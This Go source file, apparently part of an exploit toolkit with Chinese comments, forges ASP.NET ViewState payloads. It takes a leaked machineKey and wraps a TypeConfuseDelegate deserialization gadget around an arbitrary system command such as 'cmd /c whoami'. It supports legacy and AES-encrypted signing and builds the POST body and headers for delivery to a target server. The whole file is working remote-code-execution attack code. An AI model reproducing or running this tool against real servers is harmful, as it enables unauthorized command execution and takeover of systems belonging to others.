package bypass

import (
	"encoding/base64"
	"fmt"
	"net/url"
	"strings"

	"github.com/vulncheck-oss/go-exploit/dotnet"
)

// ViewStateGen 描述 ViewState 伪造参数。全部由纯 Go 实现，无外部 exe / .NET 依赖。
type ViewStateGen struct {
	Gadget     string // 默认 TypeConfuseDelegate
	Command    string // 要执行的系统命令
	Generator  string // __VIEWSTATEGENERATOR（8 位 hex）
	MachineKey MachineKey
	PagePath   string // 匿名页路径，如 /vb.aspx（现代加密模式需要）
	Legacy     bool   // 用旧版签名（generator 直接参与），对应文章 --generator 模式
	URLEncode  bool   // 输出是否 URL 编码（POST body 用）
}

// normalizeAlg 把文章里的 validationalg=HMACSHA256 映射成库需要的 sha256。
func normalizeAlg(alg string) string {
	a := strings.ToLower(strings.TrimSpace(alg))
	a = strings.TrimPrefix(a, "hmac")
	if a == "sha1" {
		return "sha1"
	}
	return "sha256"
}

// Build 生成 ViewState 字符串。
// Legacy=true：走旧版签名（CreateViewstatePayload，generator 直接参与），
// 这是文章 --generator 模式对应的路径；若同时给了非空 decryptionKey，
// 则做 AES 加密 + 签名（Protect，现代模式）。
// Legacy=false：走现代加密+签名（Protect，需 PagePath）。
func (v ViewStateGen) Build() (string, error) {
	gadget := v.Gadget
	if gadget == "" {
		gadget = "TypeConfuseDelegate"
	}
	// 拆分命令为 program + args（库API要求分开传）
	program, args := splitCommand(v.Command)

	g, ok := dotnet.CreateTypeConfuseDelegate(program, args, "LOSFormatter")
	if !ok {
		return "", fmt.Errorf("生成 %s gadget 失败", gadget)
	}

	var out string
	if v.Legacy {
		// 旧版：generator 直接参与签名（文章 --generator 模式）
		signed, ok := dotnet.CreateViewstatePayload(g, v.MachineKey.ValidationKey, v.Generator)
		if !ok {
			return "", fmt.Errorf("旧版 ViewState 签名失败")
		}
		out = signed
	} else {
		// 现代：AES 加密 + 签名，密钥经 SP800-108 由页面路径派生
		page := v.PagePath
		if page == "" {
			page = "/vb.aspx"
		}
		protected, ok := dotnet.Protect(
			v.MachineKey.DecryptionKey, v.MachineKey.ValidationKey,
			normalizeAlg(v.MachineKey.ValidationAlg), "aes", page, []byte(g))
		if !ok {
			return "", fmt.Errorf("ViewState 加密+签名失败")
		}
		out = protected
	}

	if v.URLEncode {
		out = url.QueryEscape(out)
	}
	return out, nil
}

// BuildSignedAndEncrypted 供需要同时拿到两种形态的场景使用（调试/对比）。
func (v ViewStateGen) BuildSignedAndEncrypted() (signed string, encrypted string, err error) {
	program, args := splitCommand(v.Command)
	g, ok := dotnet.CreateTypeConfuseDelegate(program, args, "LOSFormatter")
	if !ok {
		return "", "", fmt.Errorf("生成 gadget 失败")
	}
	signed, ok = dotnet.CreateViewstatePayload(g, v.MachineKey.ValidationKey, v.Generator)
	if !ok {
		return "", "", fmt.Errorf("旧版签名失败")
	}
	page := v.PagePath
	if page == "" {
		page = "/vb.aspx"
	}
	protected, ok := dotnet.Protect(
		v.MachineKey.DecryptionKey, v.MachineKey.ValidationKey,
		normalizeAlg(v.MachineKey.ValidationAlg), "aes", page, []byte(g))
	if !ok {
		return "", "", fmt.Errorf("加密签名失败")
	}
	return signed, base64.StdEncoding.EncodeToString([]byte(protected)), nil
}

// splitCommand 把 "cmd /c whoami" 拆成 program="cmd", args="/c whoami"。
// 库内部 transform.ParseCommand 也做类似处理，这里手动拆以便直接调 API。
func splitCommand(command string) (string, string) {
	s := strings.TrimSpace(command)
	if s == "" {
		return "", ""
	}
	// 处理引号包裹的可执行路径
	if s[0] == '"' {
		if i := strings.Index(s[1:], `"`); i >= 0 {
			end := i + 1
			prog := s[1:end]
			args := strings.TrimSpace(s[end+1:])
			return prog, args
		}
	}
	if i := strings.IndexAny(s, " \t"); i >= 0 {
		return s[:i], strings.TrimSpace(s[i+1:])
	}
	return s, ""
}

// BuildPostBody 构造 POST 表单体，对 ViewState 做 URL 编码。
func BuildPostBody(viewState, generator string) string {
	return "__VIEWSTATE=" + url.QueryEscape(viewState) +
		"&__VIEWSTATEGENERATOR=" + url.QueryEscape(generator)
}

// PostHeaders 返回提交 ViewState 所需的额外请求头。
// 顺序与文章报文逐字节一致：Host / Content-Type / Content-Length / Cache-Control / Connection。
// {LEN} 由 httpkit 在发送前替换为 body 字节数。
func PostHeaders() []string {
	return []string{
		"Content-Type: application/x-www-form-urlencoded",
		"Content-Length: {LEN}",
		"Cache-Control: no-cache",
		"Connection: close",
	}
}
